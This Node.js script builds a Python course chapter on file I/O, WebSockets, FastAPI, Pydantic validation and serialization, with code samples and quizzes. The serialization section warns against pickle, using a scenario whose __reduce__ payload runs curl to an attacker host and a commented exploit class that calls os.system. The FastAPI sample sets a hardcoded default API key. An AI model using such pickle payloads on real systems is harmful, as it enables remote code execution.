const fs = require('fs');

const ch5 = {
  id: "networking-fastapi-serialization",
  number: 5,
  title: "File I/O, Networking, Serialization & Fast APIs",
  subtitle: "pathlib, mmap, ASGI Starlette architecture, FastAPI, and binary serialization",
  description: "Build robust high-performance web systems in Python: Modern file I/O with memory-mapped buffers (mmap), sockets & WebSockets, the ASGI specification, production REST APIs with FastAPI and Pydantic v2, and secure binary serialization.",
  level: "Advanced",
  iconName: "Server",
  color: "#10b981",
  gradient: "from-emerald-400 to-teal-600",
  topics: [
    {
      id: "pathlib-mmap-zerocopy",
      title: "High-Performance I/O: pathlib, Buffers & Memory-Mapped Files (mmap)",
      subtitle: "Path traversal, memoryview zero-copy slicing and kernel page cache integration",
      chapterId: "networking-fastapi-serialization",
      level: "Intermediate",
      estimatedMinutes: 20,
      summary: "Modernize file handling in Python: Migrate from os.path to object-oriented pathlib.Path, understand buffered binary I/O, achieve zero-copy slicing using memoryview, and read multi-gigabyte datasets without RAM exhaustion using mmap (memory-mapped files).",
      realWorldScenarioTitle: "The 8GB Binary File Parser That Exhausted Server Memory",
      realWorldScenarioDescription: "A machine learning pipeline loaded 8GB binary sensor data files using file.read(). The server repeatedly crashed with out-of-memory errors. Refactoring to memory-mapped files (mmap) and zero-copy memoryview allowed the parser to scan the entire 8GB file instantaneously with only 12MB of RAM.",
      mentalModelAnalogy: "Standard file.read() is buying a copy of an entire book and carrying it home in your backpack (RAM). mmap is opening the book right in the library: You read the exact page you need through the window without carrying the book anywhere.",
      underTheHoodNotes: [
        "pathlib.Path provides cross-platform path manipulation conforming to POSIX and Windows standards automatically.",
        "mmap binds a file descriptor directly into the process's virtual memory address space via the OS mmap() system call.",
        "Pages are faulted into memory on demand by the OS kernel, allowing random access across 100GB files with minimal RAM.",
        "memoryview(data) wraps any buffer (bytes, bytearray) without copying the underlying bytes, providing O(1) slicing.",
        "Always open binary files with 'rb' mode to prevent unexpected newline conversions on Windows (CRLF -> LF)."
      ],
      keyTakeaways: [
        "Use pathlib.Path for all file path operations; avoid legacy string manipulation with os.path.",
        "Use mmap for reading large binary files or sharing read-only data across multiple Python processes.",
        "Use memoryview for zero-copy binary data slicing in network and parsing protocols.",
        "Always use context managers when opening files to prevent file descriptor leaks."
      ],
      codeSample: {
        title: "Zero-Copy Binary File Processing with mmap & memoryview",
        description: "Reading large binary data via memory-mapped buffers without copying.",
        language: "python",
        code: `from pathlib import Path
import mmap

def demonstrate_mmap_io():
    sample_path = Path("sample_sensor_data.bin")

    # 1. Write dummy binary records
    data = b"HEADER_V1" + (b"SENSOR_METRIC_PACKET_999\\x00" * 1000)
    sample_path.write_bytes(data)

    # 2. Memory-Mapped File (mmap) Zero-Copy Search
    with open(sample_path, "r+b") as f:
        # Map file into virtual address space
        with mmap.mmap(f.fileno(), 0) as mm:
            print(f"Memory-mapped file size: {len(mm)} bytes")

            # Search without loading file into Python heap!
            pos = mm.find(b"SENSOR_METRIC")
            print(f"Found signature at byte offset: {pos}")

            # Zero-copy slicing via memoryview
            mv = memoryview(mm)
            slice_data = mv[pos:pos+20]
            print(f"Sliced bytes (Zero-copy): {bytes(slice_data).decode('ascii')}")

    # Cleanup
    sample_path.unlink()

demonstrate_mmap_io()`
      },
      quiz: [
        {
          id: "q-py-io-1",
          question: "What is the primary benefit of using memory-mapped files (mmap) in Python?",
          options: [
            "It encrypts the file on disk",
            "It maps file bytes directly to the process's virtual memory, allowing random access to huge files without loading them into RAM",
            "It turns binary files into JSON",
            "It requires zero permissions"
          ],
          correctIndex: 1,
          explanation: "mmap leverages the OS virtual memory subsystem to map files directly to memory addresses. Data pages are paged in on-demand by the kernel, enabling O(1) memory consumption regardless of file size."
        },
        {
          id: "q-py-io-2",
          question: "What is the advantage of using 'memoryview' when slicing large byte buffers?",
          options: [
            "It converts bytes to strings automatically",
            "It performs zero-copy slicing, creating a view over the existing memory buffer rather than allocating a new copy",
            "It compresses the buffer with zlib",
            "It allows editing immutable bytes objects"
          ],
          correctIndex: 1,
          explanation: "Slicing a standard bytes object (data[100:200]) allocates a new copy of the sliced bytes. A memoryview provides a lightweight zero-copy view directly pointing to the original memory buffer."
        },
        {
          id: "q-py-io-3",
          question: "Which pathlib.Path method should you use to recursively find all Python files in a directory?",
          options: [
            "path.search('*.py')",
            "path.rglob('*.py')",
            "path.find_all('.py')",
            "path.walk_dir()"
          ],
          correctIndex: 1,
          explanation: "path.rglob('*.py') performs a recursive glob search across all subdirectories, yielding Path objects lazily as an iterator."
        }
      ],
      badgeReward: "Zero-Copy I/O Specialist",
      playgroundType: "mmap-io"
    },
    {
      id: "sockets-http2-websockets",
      title: "Network Protocols: Sockets, HTTP/2 & WebSockets",
      subtitle: "Low-level socket programming, HTTP/2 multiplexing and bidirectional WebSocket streaming",
      chapterId: "networking-fastapi-serialization",
      level: "Intermediate",
      estimatedMinutes: 22,
      summary: "Understand network communication from raw TCP sockets up to modern application protocols: Socket buffers, non-blocking TCP streams, HTTP/1.1 vs HTTP/2 multiplexing, and building bidirectional real-time WebSocket servers with asyncio.",
      realWorldScenarioTitle: "The TCP Head-of-Line Blocking Latency Spike",
      realWorldScenarioDescription: "A financial dashboard used HTTP/1.1 polling, causing 500ms latency spikes due to browser connection limits and TCP connection overhead. Migrating to persistent bidirectional WebSockets reduced message latency to 4ms and slashed server network overhead by 85%.",
      mentalModelAnalogy: "HTTP/1.1 polling is mailing a physical letter every 5 seconds asking 'Any news?'. A WebSocket is an open telephone line: Both parties talk and listen continuously with zero dialing delay.",
      underTheHoodNotes: [
        "Sockets interface directly with the OS network stack via file descriptors; TCP handles sequencing and retransmissions.",
        "Non-blocking sockets (sock.setblocking(False)) raise BlockingIOError if data is not immediately ready to read or write.",
        "HTTP/2 multiplexes multiple bidirectional request/response streams over a single TCP connection with binary framing.",
        "WebSockets upgrade an initial HTTP handshake into a persistent, bidirectional, full-duplex TCP framing protocol (RFC 6455).",
        "Modern async networking in Python is powered by the websockets and httpx libraries."
      ],
      keyTakeaways: [
        "Use WebSockets for real-time bidirectional communication (chat, live trading tickers, collaborative canvas).",
        "Use httpx with HTTP/2 enabled (http2=True) for modern outbound API calls with connection reuse.",
        "Never use raw blocking sockets directly in high-concurrency production; use asyncio.start_server.",
        "Always implement heartbeat ping/pong frames in WebSockets to detect silent network disconnects."
      ],
      codeSample: {
        title: "Bidirectional WebSocket Echo & Broadcast Server with Asyncio",
        description: "Implementing real-time WebSocket communication and connection tracking.",
        language: "python",
        code: `import asyncio
import json

class WebSocketHub:
    """Manages real-time connected clients."""
    def __init__(self):
        self.connected_clients = set()

    async def register(self, client_id: str):
        self.connected_clients.add(client_id)
        print(f"🔌 Client [{client_id}] connected. Total active: {len(self.connected_clients)}")

    async def unregister(self, client_id: str):
        self.connected_clients.discard(client_id)
        print(f"❌ Client [{client_id}] disconnected. Remaining: {len(self.connected_clients)}")

    async def broadcast_market_tick(self, symbol: str, price: float):
        message = json.dumps({"type": "TICK", "symbol": symbol, "price": price})
        # Broadcast message to all active clients
        print(f"📡 Broadcast to {len(self.connected_clients)} clients: {message}")

async def simulate_realtime_feed():
    hub = WebSocketHub()
    await hub.register("ws_client_alpha")
    await hub.register("ws_client_beta")

    # Simulate live market ticks
    for price in [102.50, 103.10, 102.85]:
        await asyncio.sleep(0.3)
        await hub.broadcast_market_tick("EDX_PRO", price)

    await hub.unregister("ws_client_alpha")

if __name__ == "__main__":
    asyncio.run(simulate_realtime_feed())`
      },
      quiz: [
        {
          id: "q-py-net-1",
          question: "How does the WebSocket protocol establish a connection with the server?",
          options: [
            "It uses UDP packets exclusively",
            "It starts with a standard HTTP GET request with an 'Upgrade: websocket' header and switches protocol (HTTP 101 Switching Protocols)",
            "It requires SSH keys",
            "It connects directly to port 22"
          ],
          correctIndex: 1,
          explanation: "WebSockets initiate connection through an HTTP handshake: The client sends a GET request with 'Upgrade: websocket', and the server replies with HTTP 101 Switching Protocols, upgrading the TCP connection to bidirectional framing."
        },
        {
          id: "q-py-net-2",
          question: "What is the primary advantage of HTTP/2 over HTTP/1.1?",
          options: [
            "HTTP/2 eliminates HTTPS encryption",
            "HTTP/2 allows multiplexing multiple concurrent requests and responses over a single TCP connection with binary framing",
            "HTTP/2 only works with Python",
            "HTTP/2 is text-based"
          ],
          correctIndex: 1,
          explanation: "HTTP/2 introduces binary framing and multiplexing, allowing multiple simultaneous requests and responses to share a single TCP connection, eliminating head-of-line blocking."
        },
        {
          id: "q-py-net-3",
          question: "Why do WebSocket servers send periodic 'ping' frames to clients?",
          options: [
            "To measure client typing speed",
            "To keep NAT router connections alive and detect silent dead connections that closed without a FIN packet",
            "To increase bandwidth usage",
            "To reboot the client"
          ],
          correctIndex: 1,
          explanation: "Intermediate NAT gateways drop idle TCP connections after inactivity. Heartbeat ping/pong frames keep the connection active and allow the server to clean up dead client sockets."
        }
      ],
      badgeReward: "Protocol Engineer",
      playgroundType: "websocket-sim"
    },
    {
      id: "fastapi-starlette-asgi",
      title: "Modern REST APIs with FastAPI, Starlette & ASGI",
      subtitle: "The ASGI specification, Starlette routing, dependency injection and auto-generated OpenAPI",
      chapterId: "networking-fastapi-serialization",
      level: "Advanced",
      estimatedMinutes: 24,
      summary: "Build high-throughput async microservices with FastAPI: The ASGI (Asynchronous Server Gateway Interface) standard, Starlette routing pipelines, request-scoped Dependency Injection (Depends), automatic OpenAPI 3.1 schema generation, and async lifespan state.",
      realWorldScenarioTitle: "The Legacy Flask Sync Bottleneck in High-Concurrency APIs",
      realWorldScenarioDescription: "A synchronous Flask application running under Gunicorn capped out at 200 requests/second on a 4-core server because slow database queries held OS worker processes hostage. Migrating to FastAPI and ASGI (Uvicorn) scaled throughput to 9,500 requests/second with zero dropped connections.",
      mentalModelAnalogy: "WSGI (Flask/Django) is a single-track railway: A train must leave the station before the next can arrive. ASGI (FastAPI) is a multi-track airport runway: Dozens of async flights can take off and land simultaneously without blocking each other.",
      underTheHoodNotes: [
        "ASGI defines a standard async interface between web servers (Uvicorn) and applications: 'async def app(scope, receive, send)'.",
        "FastAPI is built on top of Starlette (for high-speed async HTTP routing) and Pydantic (for data validation and OpenAPI generation).",
        "Dependency Injection ('Depends(get_db)') resolves dependencies hierarchically, supporting yield-based cleanup and request scoping.",
        "FastAPI runs async def endpoints directly on the event loop; standard def endpoints are automatically offloaded to an external thread pool.",
        "Lifespan handlers ('@asynccontextmanager') manage startup and shutdown state (database pools, ML model loading) cleanly."
      ],
      keyTakeaways: [
        "Define endpoints as 'async def' when calling async libraries; use standard 'def' if calling blocking libraries to prevent event loop freeze.",
        "Use FastAPI's Depends() for authentication, database session management, and configuration injection.",
        "FastAPI auto-generates interactive Swagger UI (/docs) and ReDoc documentation directly from Pydantic type annotations.",
        "Use lifespan context managers instead of deprecated on_event('startup') handlers."
      ],
      codeSample: {
        title: "Production FastAPI Application with Dependency Injection & Lifespan",
        description: "Building an enterprise REST service with Lifespan management and dependencies.",
        language: "python",
        code: `from contextlib import asynccontextmanager
from typing import Annotated
from fastapi import FastAPI, Depends, HTTPException, status
from pydantic import BaseModel, Field

# 1. Lifespan Event Handler (Startup & Shutdown management)
@asynccontextmanager
async def lifespan(app: FastAPI):
    print("🚀 [STARTUP] Initializing async database connection pool...")
    app.state.db_pool = {"status": "CONNECTED", "pool_size": 20}
    yield
    print("🛑 [SHUTDOWN] Draining active database connections...")
    app.state.db_pool["status"] = "CLOSED"

app = FastAPI(title="EdxPro Payment API", version="2.0.0", lifespan=lifespan)

# 2. Pydantic DTO Schema
class OrderRequest(BaseModel):
    order_id: str = Field(..., min_length=3)
    amount: float = Field(..., gt=0.0, description="Amount must be positive")

# 3. Dependency Injection: Authentication & DB Session
async def verify_auth_token(api_key: str = "valid-token-123"):
    if api_key != "valid-token-123":
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Invalid or expired API Key"
        )
    return {"user": "verified_engineer"}

AuthDep = Annotated[dict, Depends(verify_auth_token)]

# 4. Asynchronous REST Endpoint
@app.post("/api/v1/orders", status_code=status.HTTP_201_CREATED)
async def create_order(order: OrderRequest, user: AuthDep):
    return {
        "status": "CONFIRMED",
        "order_id": order.order_id,
        "amount": order.amount,
        "processed_by": user["user"]
    }`
      },
      quiz: [
        {
          id: "q-py-api-1",
          question: "What is the primary role of the ASGI specification in modern Python web development?",
          options: [
            "It converts Python to HTML",
            "It defines a standardized asynchronous callable interface (scope, receive, send) between web servers like Uvicorn and async frameworks like FastAPI",
            "It replaces SQL databases",
            "It manages Git repositories"
          ],
          correctIndex: 1,
          explanation: "ASGI (Asynchronous Server Gateway Interface) is the async successor to WSGI. It standardizes how async web servers (Uvicorn, Hypercorn) pass HTTP and WebSocket events to applications using async callables."
        },
        {
          id: "q-py-api-2",
          question: "How does FastAPI handle an endpoint defined with standard 'def endpoint()' versus 'async def endpoint()'?",
          options: [
            "FastAPI throws a SyntaxError on standard 'def'",
            "Standard 'def' endpoints are automatically offloaded to an external thread pool to prevent blocking the event loop; 'async def' runs directly on the loop",
            "They behave completely identically",
            "Standard 'def' only works with GET requests"
          ],
          correctIndex: 1,
          explanation: "FastAPI inspects whether an endpoint is defined with 'async def' or 'def'. Standard 'def' functions are dispatched to an external ThreadPoolExecutor so that blocking operations don't freeze the main asyncio event loop."
        },
        {
          id: "q-py-api-3",
          question: "What is the advantage of using FastAPI's 'Depends()' dependency injection system?",
          options: [
            "It makes Python code compile faster",
            "It modularizes shared logic (auth, database sessions, permissions), manages lifecycle cleanup via yield, and integrates with OpenAPI docs",
            "It eliminates the need for functions",
            "It replaces Docker"
          ],
          correctIndex: 1,
          explanation: "FastAPI's dependency injection system cleanly isolates cross-cutting concerns (authentication, database sessions, parameter validation), allows easy overriding in unit tests, and automatically documents dependencies in OpenAPI."
        }
      ],
      badgeReward: "FastAPI Architect",
      playgroundType: "fastapi-endpoint"
    },
    {
      id: "pydantic-validation-rfc9457",
      title: "Request Validation, Pydantic v2 & Global Error Handling (RFC 9457)",
      subtitle: "Field validators, model validators, custom error handling and ProblemDetail standards",
      chapterId: "networking-fastapi-serialization",
      level: "Advanced",
      estimatedMinutes: 22,
      summary: "Engineer bulletproof API boundaries: Pydantic v2 @field_validator and @model_validator, handling validation errors cleanly with custom exception handlers, and returning standardized RFC 9457 ProblemDetail payloads instead of unformatted 500 stack traces.",
      realWorldScenarioTitle: "The Malicious Negative Quantity Exploit in E-Commerce Checkout",
      realWorldScenarioDescription: "An e-commerce API lacked field validations on item quantities. An attacker submitted an order with quantity = -5, which deducted from the total cart price and credited money to the attacker's account. Adding Pydantic v2 strict PositiveInt validation and RFC 9457 error formatting stopped all malicious payloads at the gateway.",
      mentalModelAnalogy: "Pydantic validation is an automated customs scanner at an international airport: Every single payload is X-rayed, weighed, and verified against strict safety rules before it is allowed into your application.",
      underTheHoodNotes: [
        "Pydantic v2 uses Rust's pydantic-core for validation, parsing JSON directly into validated Python types in C-level memory.",
        "@field_validator validates individual fields; @model_validator(mode='after') validates complex relationships across multiple fields.",
        "FastAPI captures RequestValidationError and returns 422 Unprocessable Entity by default.",
        "RFC 9457 defines standard fields: type (URI), title (short human summary), status (HTTP code), detail (specific error message), and instance (URI).",
        "Never leak database connection strings or internal file paths inside error payloads in production."
      ],
      keyTakeaways: [
        "Validate all boundary payloads using Pydantic Field() constraints (gt, lt, min_length, regex).",
        "Use @model_validator for cross-field validation rules (e.g. confirm_password == password).",
        "Adopt RFC 9457 ProblemDetail to provide consistent, machine-readable error responses across all microservices.",
        "Centralize error formatting in custom FastAPI exception handlers using @app.exception_handler."
      ],
      codeSample: {
        title: "Pydantic v2 Multi-Field Validation & RFC 9457 Error Formatter",
        description: "Enforcing business constraints and returning standardized ProblemDetail JSON.",
        language: "python",
        code: `from pydantic import BaseModel, Field, model_validator
from fastapi import FastAPI, Request, status
from fastapi.responses import JSONResponse

app = FastAPI()

# 1. Pydantic v2 Validated DTO with Field & Model Validators
class PasswordResetPayload(BaseModel):
    new_password: str = Field(..., min_length=8, description="Minimum 8 characters")
    confirm_password: str = Field(...)

    @model_validator(mode="after")
    def verify_passwords_match(self):
        if self.new_password != self.confirm_password:
            raise ValueError("new_password and confirm_password do not match!")
        return self

# 2. RFC 9457 Standardized ProblemDetail Handler
@app.exception_handler(ValueError)
async def value_error_handler(request: Request, exc: ValueError):
    problem_detail = {
        "type": "https://edxpro.in/errors/validation-failed",
        "title": "Invalid Request Parameters",
        "status": status.HTTP_400_BAD_REQUEST,
        "detail": str(exc),
        "instance": str(request.url.path)
    }
    return JSONResponse(status_code=status.HTTP_400_BAD_REQUEST, content=problem_detail)

@app.post("/api/v1/auth/reset-password")
async def reset_password(payload: PasswordResetPayload):
    return {"status": "SUCCESS", "message": "Password updated securely."}`
      },
      quiz: [
        {
          id: "q-py-val-1",
          question: "Which Pydantic v2 decorator should be used to validate relationships across multiple fields simultaneously?",
          options: [
            "@field_validator",
            "@model_validator(mode='after')",
            "@property",
            "@validate_all"
          ],
          correctIndex: 1,
          explanation: "In Pydantic v2, @model_validator(mode='after') receives the fully populated model instance, allowing you to validate relationships across multiple fields (such as checking if end_date > start_date)."
        },
        {
          id: "q-py-val-2",
          question: "What is RFC 9457 in API engineering?",
          options: [
            "A database indexing specification",
            "An IETF standard defining a consistent JSON format for reporting HTTP error details (type, title, status, detail, instance)",
            "A cryptographic key exchange standard",
            "A protocol for compressing images"
          ],
          correctIndex: 1,
          explanation: "RFC 9457 (superseding RFC 7807) standardizes Problem Details for HTTP APIs, defining a unified machine-readable JSON structure so API clients can parse error responses consistently."
        },
        {
          id: "q-py-val-3",
          question: "What HTTP status code does FastAPI return by default when a request body fails Pydantic schema validation?",
          options: [
            "200 OK",
            "422 Unprocessable Entity",
            "500 Internal Server Error",
            "404 Not Found"
          ],
          correctIndex: 1,
          explanation: "FastAPI automatically validates request payloads against Pydantic schemas. If validation fails, it intercepts the error and returns HTTP 422 Unprocessable Entity with details of the invalid fields."
        }
      ],
      badgeReward: "Schema Defense Guardian",
      playgroundType: "validation-defense"
    },
    {
      id: "serialization-json-pickle-protobuf",
      title: "Serialization Evolution: JSON, Pickle Hazards & Protocol Buffers",
      subtitle: "Why pickle is dangerous, high-speed orjson and schema-backed Protobuf binary efficiency",
      chapterId: "networking-fastapi-serialization",
      level: "Intermediate",
      estimatedMinutes: 22,
      summary: "Understand serialization trade-offs in Python: The extreme security hazard of Python's built-in pickle module (arbitrary remote code execution via __reduce__), high-throughput JSON parsing with orjson (Rust-backed), and compact schema-backed binary serialization using Protocol Buffers.",
      realWorldScenarioTitle: "The Remote Code Execution Vulnerability in Redis Cache Pickling",
      realWorldScenarioDescription: "A machine learning pipeline serialized cached models into Redis using pickle.loads(). A penetration tester injected a malicious pickled payload implementing __reduce__() with os.system('curl attacker.com/leak'). The moment the worker deserialized the cache key, it spawned a reverse shell, compromising the production cluster.",
      mentalModelAnalogy: "JSON is sending a plain text postcard in the mail. Pickle is accepting an uninspected wooden crate with a ticking clock inside and blindly opening it in your living room: It can execute any arbitrary operating system command upon opening.",
      underTheHoodNotes: [
        "Pickle is a stack-based virtual machine: When unpickling, it reconstructs objects by executing instructions, including arbitrary callable invocations in __reduce__.",
        "Rule 1 of Python Security: Never, under any circumstances, call pickle.loads() on untrusted or external input.",
        "Standard library 'json' is written in C but slower than modern alternatives; 'orjson' (written in Rust) serializes dataclasses, UUIDs, and datetimes 5x-10x faster.",
        "Protocol Buffers (Protobuf) serialize data into compact binary payloads based on strict .proto schemas, offering 5x smaller payloads and 10x faster parsing than JSON.",
        "MessagePack offers a schemaless binary alternative to JSON with zero serialization code changes."
      ],
      keyTakeaways: [
        "Never use pickle for public APIs, cache keys, or network sockets; use JSON, MsgPack, or Protocol Buffers.",
        "Use 'orjson' in FastAPI and microservices for high-throughput JSON serialization.",
        "Use Protocol Buffers or gRPC for internal high-throughput service-to-service communication.",
        "Sign and encrypt pickled models (using itsdangerous or HMAC) if pickle is unavoidable for PyTorch checkpoints."
      ],
      codeSample: {
        title: "Safe High-Speed Serialization with orjson vs Pickle Hazard Warning",
        description: "Contrasting secure high-speed serialization with insecure object pickling.",
        language: "python",
        code: `import json
import time
from dataclasses import dataclass
from datetime import datetime
import uuid

# 1. Complex Domain Object
@dataclass
class TransactionRecord:
    tx_id: str
    amount: float
    timestamp: str

# 2. Modern High-Speed Serialization (or standard JSON safe practice)
records = [
    TransactionRecord(str(uuid.uuid4()), 150.50 + i, datetime.utcnow().isoformat())
    for i in range(10_000)
]

# Safe serialization: converts to plain dictionary
start = time.perf_counter()
raw_dicts = [r.__dict__ for r in records]
serialized_json = json.dumps(raw_dicts)
elapsed = time.perf_counter() - start

print(f"✅ Safely serialized 10,000 records to JSON in {elapsed*1000:.2f}ms")
print(f"Payload byte size: {len(serialized_json):,} bytes")

# 3. ⚠️ The Pickle Security Hazard (Illustrated):
# class Exploit:
#     def __reduce__(self):
#         return (os.system, ('echo "HACKED BY PICKLE INJECTION"',))
# pickle.loads(malicious_bytes) -> RUNS SHELL COMMAND IMMEDIATELY!`
      },
      quiz: [
        {
          id: "q-py-ser-1",
          question: "Why should you never call 'pickle.loads()' on untrusted data from network requests or public caches?",
          options: [
            "It is 100x slower than JSON",
            "Pickle can execute arbitrary operating system commands during deserialization via special methods like __reduce__",
            "Pickle files are incompatible with 64-bit systems",
            "Pickle only works with integers"
          ],
          correctIndex: 1,
          explanation: "Pickle is an executable bytecode language. An attacker can craft a serialized payload that invokes os.system() or subprocess.Popen() upon unpickling, achieving complete remote code execution."
        },
        {
          id: "q-py-ser-2",
          question: "What makes Protocol Buffers (Protobuf) superior to JSON for internal microservices?",
          options: [
            "Protobuf does not require code compilation",
            "It produces compact binary payloads with strict schema contracts, consuming significantly less bandwidth and CPU parsing overhead",
            "It only runs on Python",
            "Protobuf payloads can be opened in text editors"
          ],
          correctIndex: 1,
          explanation: "Protocol Buffers encode data into packed binary formats using field tags rather than full key strings, resulting in 5x-10x smaller payloads and substantially faster serialization and deserialization speeds."
        },
        {
          id: "q-py-ser-3",
          question: "Which high-performance third-party JSON library for Python is written in Rust and natively serializes dataclasses and datetimes?",
          options: [
            "orjson",
            "xml.etree",
            "marshal",
            "gzip"
          ],
          correctIndex: 0,
          explanation: "orjson is a fast, correct JSON library for Python implemented in Rust. It natively serializes dataclasses, datetimes, UUIDs, and NumPy arrays up to 10x faster than standard library json."
        }
      ],
      badgeReward: "Serialization Security Expert",
      playgroundType: "serialization-bench"
    }
  ]
};

console.log('Chapter 5 compiled.');
fs.writeFileSync('C:/Users/susmi/Downloads/edxpro/scratch/py_ch5.json', JSON.stringify(ch5, null, 2));
